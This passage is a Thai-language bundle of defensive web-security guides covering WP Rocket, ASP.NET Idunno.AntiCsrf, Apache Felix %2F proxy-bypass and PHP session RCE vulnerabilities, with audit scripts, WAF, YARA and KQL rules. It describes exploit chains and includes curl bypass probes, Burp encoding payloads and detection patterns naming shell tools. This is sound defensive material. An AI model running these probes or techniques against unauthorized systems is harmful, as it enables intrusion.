# RAG Bundle: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)

> รวมเอกสารหมวดเดียวกันแบบ Self-Contained พร้อม Metadata สำหรับ LangMind RAG

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/CVE-2026-125812 - ช่องโหว่ WP Rocket Unauthenticated RCE, Cloudflare WAF & Sentinel Auto-Block.md | Tags: cloudflare-waf, cve-2026-125812, rce, sentinel-soar, sigma, wordpress, wp-rocket, yara | โยงถึง: -]

# 🔴 แนวทางรับมือช่องโหว่ WP Rocket `CVE-2026-125812` (CVSS 9.8): Unauthenticated RCE, Cloudflare WAF & Sentinel Auto-Block

---

## 1. กลไกการโจมตีและเงื่อนไขความเสี่ยง (Technical Deep Dive)

**`CVE-2026-125812`** (CVSS **9.8 Critical**, ยืนยัน Active Exploitation ในวงกว้างโดย Patchstack) กระทบปลั๊กอินยอดนิยม **WP Rocket เวอร์ชัน `3.15` ถึง `3.24.1`** (แก้ไขใน **`3.24.2`**):

- **เงื่อนไขเปิดช่องโหว่ (Precondition):** เว็บไซต์เปิดใช้งานฟีเจอร์อย่างน้อย 1 ใน 2 ตัวนี้ *(ซึ่งเว็บไซต์ที่จูนความเร็วมักเปิดไว้ และเว็บที่ License หมดอายุจะไม่ Auto-update เป็น 3.24.2!)*:
  1. `LazyLoad for CSS background images` (`lazyload_css_bg_img`)
  2. `Self-host Google Fonts` (`host_fonts_locally`)
- **ลำดับ Exploit Chain (SSRF-to-File-Write ➔ RCE):**
  1. ยิง `POST /wp-admin/admin-ajax.php` พร้อมพารามิเตอร์ `action=rocket_beacon` โดยไม่ต้องล็อกอินใดๆ
  2. อาศัยจุดบกพร่องการตรวจ URL ร่วมกับ **Path Traversal** ใน `FilesystemCache::generate_path()`
  3. สั่งให้ Web Server ดึง Payload PHP จากภายนอก (เช่น `*.trycloudflare.com` หรือ `*.nip.io`) มาเขียนเป็นไฟล์ `.php` (เช่น `wp-media-*.php`) ลงใน Web Root แล้วเรียกเปิดผ่าน HTTP เพื่อรันโค้ดยึดเซิร์ฟเวอร์ทันที

---

## 2. สคริปต์ตรวจสอบและปิดช่องโหว่ฉุกเฉินด้วย WP-CLI (`bash`)

สำหรับองค์กรที่มีหลายเว็บหรือติดปัญหา License หมดอายุจนยังอัปเดตเป็น `3.24.2+` ไม่ทัน:

```bash
#!/usr/bin/env bash
echo "=== 1. Check WP Rocket Version ==="
wp plugin get wp-rocket --fields=name,status,version

echo "=== 2. Check Vulnerable Settings ==="
wp option pluck wp_rocket_settings lazyload_css_bg_img
wp option pluck wp_rocket_settings host_fonts_locally

# ปิดฟีเจอร์เสี่ยงทันทีหากยังอัปเดตเป็น 3.24.2 ไม่ได้:
# wp option patch update wp_rocket_settings lazyload_css_bg_img 0
# wp option patch update wp_rocket_settings host_fonts_locally 0

echo "=== 3. Hunt Suspicious PHP Web Shells ==="
find wp-content/wp-rocket-config wp-content/uploads -type f -name "*.php" ! -name "index.php" -ls 2>/dev/null
find wp-content -maxdepth 1 -type f -name "*.php" ! -name "index.php" -ls 2>/dev/null

echo "=== 4. Audit Admin Users ==="
wp user list --role=administrator --fields=ID,user_login,user_email,user_registered
```

> [!warning] สำคัญมากด้าน Incident Response
> การอัปเดตเป็น `3.24.2` หยุดได้เฉพาะการยิงเข้ามาใหม่ **แต่ไม่ได้ลบ Web Shell (`.php`) หรือบัญชี Admin เถื่อนที่ถูกฝังไว้ก่อนหน้า!** หากพบไฟล์แปลกปลอมต้องเก็บหลักฐาน ล้างระบบ และเปลี่ยนรหัสผ่านใน `wp-config.php` ทันที

---

## 3. กฎป้องกันขอบเครือข่ายบน Cloudflare WAF Custom Rules

### Rule 1: บล็อกการเรียกใช้ Web Shell `.php` ในโฟลเดอร์แคช/อัปโหลด *(ใช้ได้ทุก Plan ฟรีและเสียเงิน!)*
```text
(
  lower(http.request.uri.path) contains "/wp-content/uploads/"
  or lower(http.request.uri.path) contains "/wp-content/wp-rocket-config/"
  or lower(http.request.uri.path) contains "/wp-content/cache/"
  or lower(http.request.uri.path) contains "/wp-media-"
)
and ends_with(lower(http.request.uri.path), ".php")
```

### Rule 2: บล็อก Payload โจมตี `rocket_beacon` *(สำหรับ Business / Enterprise ที่ตรวจ Body ได้)*
```text
(
  http.request.method eq "POST"
  and lower(http.request.uri.path) contains "/wp-admin/admin-ajax.php"
  and (lower(http.request.uri.query) contains "rocket_beacon" or lower(http.request.body.raw) contains "rocket_beacon")
  and (
    lower(http.request.uri.query) contains ".." or lower(http.request.uri.query) contains "%2e%2e"
    or lower(http.request.uri.query) contains ".php" or lower(http.request.uri.query) contains "trycloudflare.com"
    or lower(http.request.body.raw) contains ".." or lower(http.request.body.raw) contains "%2e%2e"
    or lower(http.request.body.raw) contains ".php" or lower(http.request.body.raw) contains "trycloudflare.com"
  )
)
```

---

## 4. กฎตรวจจับ Sigma, YARA และการบล็อก IP อัตโนมัติผ่าน Sentinel SOAR

### YARA Rule สแกนหา PHP Web Shell ในโฟลเดอร์ `wp-content/`
```yara
rule Suspicious_WPRocket_CVE_2026_125812_Dropped_PHP {
    meta:
        description = "Detects suspicious PHP web shells or droppers commonly planted via WP Rocket CVE-2026-125812"
        cve = "CVE-2026-125812"
        severity = "high"
    strings:
        $php_tag = "<?php" nocase
        $exec1 = "eval(" nocase
        $exec2 = "assert(" nocase
        $exec3 = "system(" nocase
        $exec4 = "shell_exec(" nocase
        $exec5 = "passthru(" nocase
        $exec6 = "base64_decode(" nocase
        $req1  = "$_POST[" nocase
        $req2  = "$_GET[" nocase
        $req3  = "$_REQUEST[" nocase
        $req4  = "php://input" nocase
    condition:
        $php_tag and (1 of ($exec*)) and (1 of ($req*)) and filesize < 512KB
}
```

### ระบบตอบสนองอัตโนมัติ Sentinel ➔ Cloudflare Zone IP Access Rules
เมื่อ KQL ตรวจพบ IP ยิง Payload เข้า `rocket_beacon` ตัว Logic App Playbook (`Block-Cloudflare-CVE-2026-125812`) จะดึง Cloudflare API Token จาก Azure Key Vault (เปิด `secureData`), กรองข้าม Private IP (`10.x`, `192.168.x`, `172.16.x`), แล้วยิง `POST /zones/{zone_id}/firewall/access_rules/rules` (`mode: "block"`) พร้อมติดป้าย `Cloudflare-AutoBlocked` บนเคส Sentinel ทันที

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/CVE-2026-131914 - ช่องโหว่ ASP.NET Idunno.AntiCsrf Deserialization RCE, KQL & กฎ WAF.md | Tags: asp-net, cisa-kev, cloudflare-waf, cve-2026-131914, iis, insecure-deserialization, kql, modsecurity, rce | โยงถึง: -]

# 🔴 รับมือช่องโหว่ CVE-2026-131914 บน ASP.NET (`Idunno.AntiCsrf`): Insecure Deserialization RCE, Hunting & WAF

---

## 1. สรุปสถานการณ์และจุดอ่อนเชิงเทคนิคที่มักถูกมองข้าม

- **ความรุนแรงและสถานะการโจมตีจริง:** **CVSS 4.0 = 9.3 (Critical)** — **Mandiant** และ **watchTowr Intel** ยืนยันการสแกนและโจมตีจริงในวงกว้างตั้งแต่วันที่ 18 พ.ย. 2026 และถูกเพิ่มเข้าบัญชี **CISA KEV** เมื่อวันที่ **24 พ.ย. 2026**
- **ขอบเขตผลกระทบ:** กระทบเฉพาะแอปพลิเคชัน **ASP.NET WebForms** ที่ติดตั้งไลบรารี Third-party **`Idunno.AntiCsrf` เวอร์ชัน `<= 0.9.1 Beta` (`DLL v0.9.1.0`)** *(ไม่ใช่ช่องโหว่ของตัว ASP.NET WebForms เอง)*
- **ไม่มี Patch อย่างเป็นทางการ (Abandonedware):** โปรเจกต์ยุติการพัฒนามาตั้งแต่ **เดือนธันวาคม 2008** ทางแก้ถาวรทางเดียวคือ **ถอด `Idunno.AntiCsrf` ออก** แล้วเปลี่ยนไปใช้กลไกมาตรฐานที่ยังได้รับการดูแล เช่น `System.Web.Helpers.AntiForgery` หรือ ASP.NET Core `IAntiforgery`

### 3 กลไกเชิงเทคนิคที่ทีมป้องกันต้องระวังเป็นพิเศษ
1. **Insecure Deserialization ก่อนขั้นตรวจ Token:** ตัว `AntiCsrfModule` เรียกใช้ `new ObjectStateFormatter()` แบบไม่ระบุ Key (ไม่มีการตรวจ MAC, Digital Signature หรือ `machineKey`) เพื่อแปลงค่า Token จาก Form Field ซึ่งหากเป็น Object ซับซ้อนจะถูกส่งต่อไปยัง **`BinaryFormatter`** ทำให้รัน Gadget Chain RCE ภายใต้สิทธิ์ **`w3wp.exe`** ได้ทันทีโดยไม่ต้องยืนยันตัวตน (Unauthenticated RCE)
2. **โจมตีได้แทบทุกหน้า `.aspx`:** โมดูลทำงานในจังหวะ **`PreRequestHandlerExecute`** (ก่อนเข้า Page Lifecycle) ผู้โจมตีเพียงส่ง `HTTP POST` ที่มี Cookie ค่าใดก็ได้ที่ไม่ใช่ค่าว่างพร้อม Payload ไปยังหน้า `.aspx` ใดก็ได้ แม้หน้านั้นจะไม่มีฟอร์มหรือหน้า Login ก็ตาม
3. **กับดักชื่อฟิลด์ `RaiseException` ตอนตั้งกฎ WAF:** ตามปกติไลบรารีใช้ Cookie ชื่อ `__CSRFCOOKIE` และ Form Field ชื่อ `__CSRFTOKEN` **แต่หากไฟล์ `Web.config` ไม่ได้ประกาศแท็ก `<csrfSettings>` เอาไว้ บั๊กในโค้ดจะเขียนทับชื่อ Form Field กลายเป็นคำว่า `RaiseException` แทน!** ดังนั้นการตั้ง WAF ดักแค่ `__CSRFTOKEN` อย่างเดียวจะหลุดเครื่องที่ติดบั๊กนี้ทันที

---

## 2. สคริปต์ PowerShell สแกนหา `Idunno.AntiCsrf` บนเครื่อง IIS Server

เนื่องจากไลบรารีเก่ามากและมักถูกวางเป็นไฟล์ `.dll` ตรงๆ ในโฟลเดอร์ `bin` โดยไม่ผ่าน NuGet (ขนาดมาตรฐาน `69,632` หรือ `70,144` bytes) จึงต้องสแกนระดับไฟล์ควบคู่กับ `Web.config`:

```powershell
# รันด้วยสิทธิ์ Administrator บนเครื่อง IIS Server
$SearchPaths = @("C:\inetpub", "D:\inetpub") # เพิ่ม Path ของ Web Root อื่นๆ ที่องค์กรใช้งาน
$ExistingPaths = $SearchPaths | Where-Object { Test-Path $_ }

Write-Host "[*] เริ่มตรวจสอบ Idunno.AntiCsrf บนเครื่อง $env:COMPUTERNAME ..." -ForegroundColor Cyan

# 1. ค้นหาไฟล์ Idunno.AntiCsrf.dll
Write-Host "`n[+] 1. ตรวจสอบไฟล์ DLL:" -ForegroundColor Yellow
$DllFiles = Get-ChildItem -Path $ExistingPaths -Filter "*AntiCsrf*.dll" -Recurse -ErrorAction SilentlyContinue

if ($DllFiles) {
    foreach ($dll in $DllFiles) {
        $hash = (Get-FileHash -Path $dll.FullName -Algorithm SHA256).Hash
        $ver  = $dll.VersionInfo.FileVersion
        Write-Host "  [FOUND] $($dll.FullName)" -ForegroundColor Red
        Write-Host "          Size: $($dll.Length) bytes | Version: $ver | SHA256: $hash"
    }
} else {
    Write-Host "  [-] ไม่พบไฟล์ *AntiCsrf*.dll ใน Path ที่กำหนด" -ForegroundColor Green
}

# 2. ค้นหาการเรียกใช้ใน Web.config และเช็กบั๊กฟิลด์ RaiseException
Write-Host "`n[+] 2. ตรวจสอบไฟล์ Web.config:" -ForegroundColor Yellow
$ConfigFiles = Get-ChildItem -Path $ExistingPaths -Filter "Web.config" -Recurse -ErrorAction SilentlyContinue

foreach ($cfg in $ConfigFiles) {
    $content = Get-Content -Path $cfg.FullName -Raw -ErrorAction SilentlyContinue
    if ($content -match "Idunno\.AntiCsrf|AntiCsrfModule") {
        $hasSettings = $content -match "<csrfSettings"
        $fieldNote = if ($hasSettings) {
            "มี <csrfSettings> (เช็กชื่อ attribute formFieldName ในไฟล์)"
        } else {
            "ไม่มี <csrfSettings> (ติดบั๊กชื่อฟิลด์กลายเป็น RaiseException!)"
        }
        Write-Host "  [FOUND] $($cfg.FullName)" -ForegroundColor Red
        Write-Host "          Status: $fieldNote" -ForegroundColor Magenta
    }
}

Write-Host "`n[*] เสร็จสิ้นการตรวจสอบ" -ForegroundColor Cyan
```

---

## 3. ชุดคำสั่ง KQL สำหรับ Hunting บน Defender XDR & Microsoft Sentinel

### 3.1 กวาดหาเครื่อง IIS ที่โหลด `Idunno.AntiCsrf` อยู่ใน `w3wp.exe` ทั้งองค์กร (Defender XDR)
```kql
DeviceImageLoadEvents
| where Timestamp > ago(30d)
| where InitiatingProcessFileName =~ "w3wp.exe"
| where FileName has "AntiCsrf" or FolderPath has "Idunno.AntiCsrf"
| summarize FirstSeen=min(Timestamp), LastSeen=max(Timestamp), Count=count()
    by DeviceName, FileName, FolderPath, SHA256
| order by LastSeen desc
```

### 3.2 ตรวจจับการรันคำสั่ง RCE / Spawn Shell จาก `w3wp.exe` (Defender XDR)
```kql
DeviceProcessEvents
| where Timestamp > ago(14d)
| where InitiatingProcessFileName =~ "w3wp.exe"
| where FileName in~ (
    "cmd.exe", "powershell.exe", "pwsh.exe", "wscript.exe", "cscript.exe",
    "mshta.exe", "certutil.exe", "bitsadmin.exe", "rundll32.exe", "whoami.exe", "net.exe"
)
| project Timestamp, DeviceName, AccountName, InitiatingProcessCommandLine, FileName, ProcessCommandLine
| order by Timestamp desc
```

### 3.3 ล่าร่องรอย Probe / Exploit ใน IIS Access Log ตั้งแต่วันที่ 18 พ.ย. 2026 (Microsoft Sentinel)
```kql
W3CIISLog
| where TimeGenerated >= datetime(2026-11-18T00:00:00Z)
| where csMethod =~ "POST"
| where csUriStem endswith ".aspx"
| where scStatus in ("500", "302")
| summarize
    HitCount = count(),
    DistinctURIs = dcount(csUriStem),
    SampleURIs = make_set(csUriStem, 5),
    UserAgents = make_set(csUserAgent, 3)
    by cIP, sSiteName, scStatus
| where HitCount > 5
| order by HitCount desc
```
> ⚠️ **หมายเหตุ:** หากพบร่องรอยการเจาะสำเร็จ ให้รีบ **Rotate `machineKey` และ Database Credentials ใน `Web.config` ทันที** เพราะผู้โจมตีสามารถอ่านไฟล์ผ่านสิทธิ์ของ `w3wp.exe` ได้

---

## 4. กฎ Virtual Patching บน WAF (ครอบคลุมทั้ง `__CSRFTOKEN` และ `RaiseException`)

### 4.1 ModSecurity Custom Rules (Apache / Nginx / IIS)
ดักทั้ง Signature ของ `ObjectStateFormatter` (`/wEy`) / `BinaryFormatter` (`AAEAAAD/////` พร้อม Base64 Shift) และขนาด Token ที่ยาวผิดปกติ (`> 256` ตัวอักษร):

```apache
# Rule 1: บล็อก Signature ของ ObjectStateFormatter และ BinaryFormatter
SecRule ARGS_POST:__CSRFTOKEN|ARGS_POST:RaiseException "@rx (?i)(^/wEy|AAEAAAD/{5}|BAAEAAAD/{4}|ABAAEAAAD/{3})" \
    "id:20261319141,\
    phase:2,\
    deny,\
    status:403,\
    log,\
    t:none,t:urlDecodeUni,\
    msg:'CVE-2026-131914: Potential Idunno.AntiCsrf Insecure Deserialization Payload Detected',\
    tag:'CVE-2026-131914',\
    tag:'attack-rce',\
    severity:'CRITICAL'"

# Rule 2: บล็อก Token ที่มีขนาดยาวผิดปกติ (> 256 ตัวอักษร) ป้องกัน Gadget Chain รูปแบบอื่น
SecRule ARGS_POST:__CSRFTOKEN|ARGS_POST:RaiseException "@gt 256" \
    "id:20261319142,\
    phase:2,\
    deny,\
    status:403,\
    log,\
    t:none,t:length,\
    msg:'CVE-2026-131914: Oversized Idunno.AntiCsrf Token Detected',\
    tag:'CVE-2026-131914',\
    severity:'CRITICAL'"
```

### 4.2 Cloudflare WAF Custom Rules
- **แบบที่ A (สำหรับแผน Pro ขึ้นไป — ไม่ใช้ Regex):**
```text
(http.request.method eq "POST") and
(
  http.request.body.raw contains "__CSRFTOKEN=" or
  http.request.body.raw contains "RaiseException="
) and
(
  http.request.body.raw contains "AAEAAAD/////" or
  http.request.body.raw contains "AAEAAAD%2F%2F%2F%2F%2F" or
  http.request.body.raw contains "/wEy" or
  http.request.body.raw contains "%2FwEy"
)
```
- **แบบที่ B (สำหรับแผน Business / Enterprise — ใช้ Regex ตรวจ Base64 Shift + ความยาว `> 256`):**
```text
(http.request.method eq "POST") and
(
  any(http.request.body.form.values["__CSRFTOKEN"][*] matches "(?i)(^/wEy|AAEAAAD/{5}|BAAEAAAD/{4}|ABAAEAAAD/{3}|^.{257,})") or
  any(http.request.body.form.values["RaiseException"][*] matches "(?i)(^/wEy|AAEAAAD/{5}|BAAEAAAD/{4}|ABAAEAAAD/{3}|^.{257,})")
)
```

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/กรณีศึกษา Apache Felix (admin-admin) & Encoded Slash (%2F) Bypass - ตั้งค่า Nginx-HAProxy & ทดสอบด้วย cURL-Burp Suite.md | Tags: apache-felix, burp-suite, default-credentials, forgerock, haproxy, nginx, reverse-proxy-bypass, url-encoding, waf | โยงถึง: คู่มือ modsecurity waf & การจูน owasp crs ลด false positive ร่วมกับ elk kql, splunk spl & slack alert]

# 🚗 กรณีศึกษา `Apache Felix` (`admin:admin`) & `Encoded Slash (%2F)` Reverse Proxy Bypass: ตั้งค่า Nginx/HAProxy & ทดสอบด้วย cURL/Burp Suite

> **แหล่งอ้างอิง:** งานวิจัยโดย **Shubham Shah** และ **Sam Curry** (*"Default Admin:Admin Server Password Found at Automotive Brands"*) ที่ตรวจพบเซิร์ฟเวอร์ระบบ **ForgeRock IAM** ของแบรนด์รถยนต์ระดับโลกเปิดทิ้งหน้า **Apache Felix OSGi Admin Console (`/system/console`)** ด้วยรหัสผ่านเริ่มต้น `admin:admin` และสามารถทะลุ Path-Based Access Control ของ Reverse Proxy ได้ด้วย `%2F`

---

## 1. กลไกช่องโหว่: ทำไม `%2F` ถึงเจาะทะลุ Reverse Proxy ไปได้?

1. **ความไม่ตรงกันของการตีความ URI (`URI Normalization Mismatch`):**
   - **Reverse Proxy ด่านหน้า** ตรวจกฎบล็อกคำว่า `/system/console` จาก Raw URI ตรงๆ เมื่อผู้โจมตีส่ง `/system%2fconsole` หรือ `/%2Fsystem%2Fconsole` ตัว Proxy มองว่าไม่ตรงกับกฎ จึงปล่อยผ่านไปยัง Backend
   - **Application Server ด้านหลัง (Tomcat / ForgeRock / Apache Felix)** ทำการ URL Decode แปลง `%2F` กลับมาเป็น `/` ก่อนจับคู่ Route ทำให้เข้าถึงหน้า `/system/console` ได้สำเร็จ
2. **ผลกระทบระดับวิกฤต (`OSGi Bundle RCE & Full IAM Takeover`):**
   - เมื่อล็อกอินด้วย Default Credential `admin:admin` สำเร็จ ผู้โจมตีจะได้สิทธิ์ System Administrator สูงสุด สามารถอัปโหลด **OSGi Bundle** เพื่อรันโค้ดอันตราย (**RCE**), ดึง Database Connection Strings และเข้าถึงข้อมูล Identity/Telematics ของลูกค้าทั้งระบบ

---

## 2. การตั้งค่า `Nginx` และ `HAProxy` เพื่อสกัด Encoded Slash & Path Traversal

### 2.1 Nginx Configuration (ตรวจทั้ง Raw `$request_uri` + Normalized `$uri` + จำกัดวง IP)
> ⚠️ **ข้อควรระวังสำคัญใน Nginx:** ในบล็อก `proxy_pass` ห้ามต่อท้ายด้วย `$request_uri` ดิบโดยไม่สกัด `%2f` ก่อนเด็ดขาด เพราะจะเป็นการส่ง Payload ที่ยังไม่ Normalize ทะลุไปถึง Backend!

```nginx
server {
    listen 443 ssl;
    server_name api.example.com;

    # 1. ปฏิเสธ Encoded Slash (%2f) และ Double Encoding (%252f) ตั้งแต่ระดับ Raw Request URI ทันที
    if ($request_uri ~* "(?:%2f|%252f)") {
        return 403;
    }

    # 2. บล็อก Path Traversal ทั้งแบบปกติและแบบเข้ารหัส (%2e%2e / %5c)
    if ($request_uri ~* "(?:\.\.|%2e%2e)(?:/|\\|%2f|%5c)") {
        return 403;
    }

    # 3. ล็อก Management Path บนตัวแปร $uri (ที่ผ่านการ Normalize แล้ว) ให้อนุญาตเฉพาะ Management VPN/Subnet
    location ^~ /system/console {
        allow 192.168.99.0/24;
        deny all;
        proxy_pass http://backend_server;
    }

    location / {
        proxy_pass http://backend_server;
    }
}
```

### 2.2 HAProxy Configuration (รองรับทั้ง ACL ดิบ และ `normalize-uri` ใน HAProxy 2.4+)
```haproxy
frontend web_front
    bind *:443 ssl crt /etc/ssl/certs/site.pem

    # แนวทางที่ 1: จัดรูป URI ให้เป็นมาตรฐานก่อนตรวจ ACL (แนะนำสำหรับ HAProxy 2.4+)
    http-request normalize-uri path-merge-slashes
    http-request normalize-uri path-strip-dot

    # แนวทางที่ 2: ดักจับ %2f และ %252f ใน Raw Request URI เสริมอีกชั้น (ใช้ได้ทุกเวอร์ชัน)
    acl has_encoded_slash req.uri -m sub -i %2f %252f
    http-request deny deny_status 403 if has_encoded_slash

    # บล็อก Path จัดการระบบ
    acl restrict_admin path_beg /system/console /jmx-console /manager
    http-request deny deny_status 403 if restrict_admin

    default_backend web_backend
```

---

## 3. วิธีทดสอบเจาะระบบยืนยันผลป้องกันด้วย `cURL` & `Burp Suite` (เฉพาะระบบที่ได้รับอนุญาต)

### 3.1 การยิง Raw URI ด้วย `cURL` (ป้องกันไม่ให้ Client แอบ Normalize เองก่อนส่ง)
```bash
# 1. แม่นยำที่สุด: บังคับเขียนทับ Request Line ตรงๆ ด้วย --request-target
curl -i -s --request-target "/system%2fconsole" "https://api.example.com/"

# 2. ทดสอบ Basic Encoding และ Double Encoding (%252f) ด้วย --path-as-is
curl -i -s --path-as-is "https://api.example.com/system%2fconsole"
curl -i -s --path-as-is "https://api.example.com/system%252fconsole"
```
- **เกณฑ์ตัดสินผลลัพธ์:**
  - ✅ **`403 Forbidden` จาก Proxy/WAF:** บล็อกสำเร็จตั้งแต่ด่านหน้า
  - ❌ **`200 OK` / `302 Found` / `401 Unauthorized`:** ทะลุถึง Backend แล้ว (มีช่องโหว่!)
  - ⚠️ **`404 Not Found` จากฝั่ง Backend:** แปลว่า Request ทะลุ Proxy เข้าไปแล้วแต่ Path ไม่ตรง ต้องปรับกฎที่ Proxy ให้คืน `403` ด่านหน้าเสมอ

### 3.2 การทดสอบด้วย `Burp Suite Repeater` & `Intruder`
- **ใน `Repeater`:** ส่ง Request เข้า Repeater (`Ctrl+R`) แก้บรรทัดแรกในมุมมอง Raw เป็นเช่น `GET /valid-path/..%2fsystem/console HTTP/1.1` และคลิกไอคอนเฟืองตรวจสอบว่า **ไม่ได้ติ๊ก *"Update URL encoding"*** ก่อนกด Send
- **ใน `Intruder` (Fuzzing อักขระพิเศษ):** เลือกโหมด **Sniper** ครอบตำแหน่ง `GET /system§/§console HTTP/1.1` ใส่รายการ Payload (`%2f`, `%2F`, `%252f`, `%c0%af`, `%e0%80%af`, `..%2f`) และ **จุดสำคัญที่สุด: เลื่อนลงล่างสุดของแท็บ Payloads นำเครื่องหมายถูกออกจากช่อง `"URL-encode these characters"`** เพื่อไม่ให้ Burp แปลง `%` ซ้ำเป็น `%25`

---

## 4. กลยุทธ์ตั้งค่า WAF สกัดกั้น Automated Fuzzing / Scanners (5 ชั้น)

1. **Rate Limiting ทั้งระดับ IP และ Session/JWT:** บล็อกหรือหน่วงเวลา (`Tarpit`) เมื่อยิงถี่เกินเกณฑ์ (เช่น > 50 requests ใน 10 วินาที) ร่วมกับการนับผ่าน Session/Token เพื่อกัน IP Rotation
2. **ตรวจจับ Error Rate Spikes & URI Variance:** ขึ้นบัญชีดำอัตโนมัติเมื่อ IP ใดก่อให้เกิด `403/404/405/500` พุ่งสูงผิดปกติ (เช่น > 20 ครั้ง/นาที)
3. **Header & User-Agent Inspection:** บล็อก Default Scanner User-Agents (`BurpSuite`, `ffuf`, `python-requests`, `Go-http-client`) และเพิ่มคะแนนความเสี่ยงหากขาด Browser Headers มาตรฐาน (`Sec-Fetch-Dest`, `Sec-Ch-Ua`)
4. **Hidden Honeypot Links:** ฝังลิงก์กับดักที่ซ่อนด้วย CSS (`display: none;`) ซึ่งผู้ใช้จริงมองไม่เห็น แต่บอทกวาดลิงก์จะวิ่งเข้าชนและถูกแบนได้ทันทีโดยไม่เกิด False Positive
5. **Dynamic JS Challenge:** บังคับประมวลผล JavaScript เล็กๆ เมื่อคะแนนความเสี่ยงสูง เพื่อคัดกรองเครื่องมือ Fuzzing ทั่วไปออกจากเบราว์เซอร์จริง

> 🔗 **อ่านต่อคู่มือเขียนกฎ ModSecurity & จูน OWASP CRS:** คู่มือ ModSecurity WAF & การจูน OWASP CRS ลด False Positive ร่วมกับ ELK KQL, Splunk SPL & Slack Alert

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/ช่องโหว่วิกฤต PHP (CVE-2026-115560 Upload Progress RCE & CVE-2026-126714 phpAfterShell) - WAF & Linux DFIR.md | Tags: cloudflare-waf, cve-2026-115560, cve-2026-126714, linux-forensics, modsecurity, php, phpaftershell, rce, webshell | โยงถึง: -]

# 🐘 รับมือช่องโหว่วิกฤต PHP (`CVE-2026-115560` Upload Progress RCE & `CVE-2026-126714` phpAfterShell): WAF & Linux DFIR

---

## 1. สรุปช่องโหว่สำคัญในแพตช์ PHP Security Update (8 รายการ — 7 Critical)

1. **`CVE-2026-115560` (`Session Upload Progress RCE`):**
   - **เงื่อนไข:** เปิดใช้งาน `session.upload_progress.enabled = On` (ซึ่งเป็นค่าเริ่มต้นใน PHP หลายรุ่น)
   - **กลไก:** ผู้โจมตีจากระยะไกลส่งคำขอ `multipart/form-data` พร้อมพารามิเตอร์ `PHP_SESSION_UPLOAD_PROGRESS` ที่ดัดแปลงพิเศษเพื่อแทรกโค้ดลงไฟล์ Session และนำไปสู่ **Unauthenticated RCE**
2. **`CVE-2026-126714` (`phpAfterShell` — TOCTOU Race Condition):**
   - **กลไก:** ช่องโหว่ Time-of-Check to Time-of-Use ในการจัดเก็บไฟล์ Session ทำให้ผู้ที่มีสิทธิ์จำกัดบนเครื่องหรือใน Shared Hosting สับเปลี่ยนไฟล์ Session ในเสี้ยววินาทีเพื่อยกระดับสิทธิ์รันคำสั่งในนาม Web Server Process

### การแก้ไขและการบรรเทาความเสี่ยงชั่วคราวใน `php.ini`
- **อัปเดต PHP เป็นเวอร์ชันแพตช์ล่าสุด** แล้วสั่ง Restart `php-fpm` / `apache2` / `nginx` (หรือ Rebuild Docker Image ใหม่)
- **ปิดฟีเจอร์ชั่วคราวหากยังอัปเดตไม่ได้:** ตั้งค่า `session.upload_progress.enabled = Off` ใน `php.ini` แล้วตรวจยืนยันด้วย `php -i | grep session.upload_progress`
- **แยกสิทธิ์โฟลเดอร์ Session (กัน `phpAfterShell`):** ตรวจ `session.save_path` กำหนดสิทธิ์ `chmod 700` หรือ `1733` และแยก PHP-FPM Pool + โฟลเดอร์ Session ของแต่ละเว็บไซต์ออกจากกันเด็ดขาด

---

## 2. กฎ Virtual Patching บน WAF & วิธีป้องกัน Multipart Padding Bypass

### 2.1 ModSecurity Rules (บล็อกพารามิเตอร์ `PHP_SESSION_UPLOAD_PROGRESS` ทั้งใน Args และ Raw Body)
```apache
SecRule REQUEST_HEADERS:Content-Type "@beginsWith multipart/form-data" \
    "id:100101,\
    phase:2,\
    deny,\
    status:403,\
    log,\
    msg:'Virtual Patch: Blocked PHP_SESSION_UPLOAD_PROGRESS attempt (CVE-2026-115560)',\
    tag:'CVE-2026-115560',\
    severity:'CRITICAL',\
    t:none,t:lowercase,\
    chain"
    SecRule ARGS_NAMES|REQUEST_BODY "@rx (?i)\bPHP_SESSION_UPLOAD_PROGRESS\b" \
        "t:none,t:urlDecodeUni"
```

### 2.2 Cloudflare WAF Custom Rule
```text
(
  http.request.method eq "POST" and
  lower(http.request.headers["content-type"][0]) contains "multipart/form-data" and
  (
    any(http.request.body.form.names[*] == "PHP_SESSION_UPLOAD_PROGRESS") or
    lower(http.request.body.raw) contains "php_session_upload_progress"
  )
)
```
> ⚠️ **ระวังเทคนิค Multipart Padding Bypass:** ผู้โจมตีอาจยัดข้อมูลขยะขนาดใหญ่ไว้ต้นฟอร์มเพื่อดัน `PHP_SESSION_UPLOAD_PROGRESS` ให้พ้นระยะตรวจของ WAF — ต้องตั้ง **`SecRequestBodyLimitAction Reject`** ใน ModSecurity และจำกัด `client_max_body_size` บน Nginx ให้พอดีกับการใช้งานจริงเสมอ (และหากแก้ชื่อ `session.upload_progress.name` ใน `php.ini` ไว้เป็นชื่ออื่น อย่าลืมเพิ่มชื่อนั้นเข้ากฎ WAF ด้วย)

---

## 3. สคริปต์ Bash ตรวจหาร่องรอยการโจมตีและ Web Shell แบบ Read-Only (`check_php_rce.sh`)

```bash
#!/bin/bash
WEB_ROOT="${1:-/var/www/html}"
REPORT_FILE="/tmp/cve_2026_115560_audit_$(date +%Y%m%d_%H%M%S).txt"

echo "=== เริ่มการตรวจสอบร่องรอย CVE-2026-115560 ($WEB_ROOT) ===" | tee "$REPORT_FILE"
php -v | head -n 1 | tee -a "$REPORT_FILE"
php -i 2>/dev/null | grep -E "session\.(save_path|upload_progress\.enabled)" | tee -a "$REPORT_FILE"

echo -e "\n[1] สแกนไฟล์ PHP Session ที่อาจมี Payload ฝังอยู่:" | tee -a "$REPORT_FILE"
for dir in "/var/lib/php/sessions" "/var/lib/php/session" "/tmp"; do
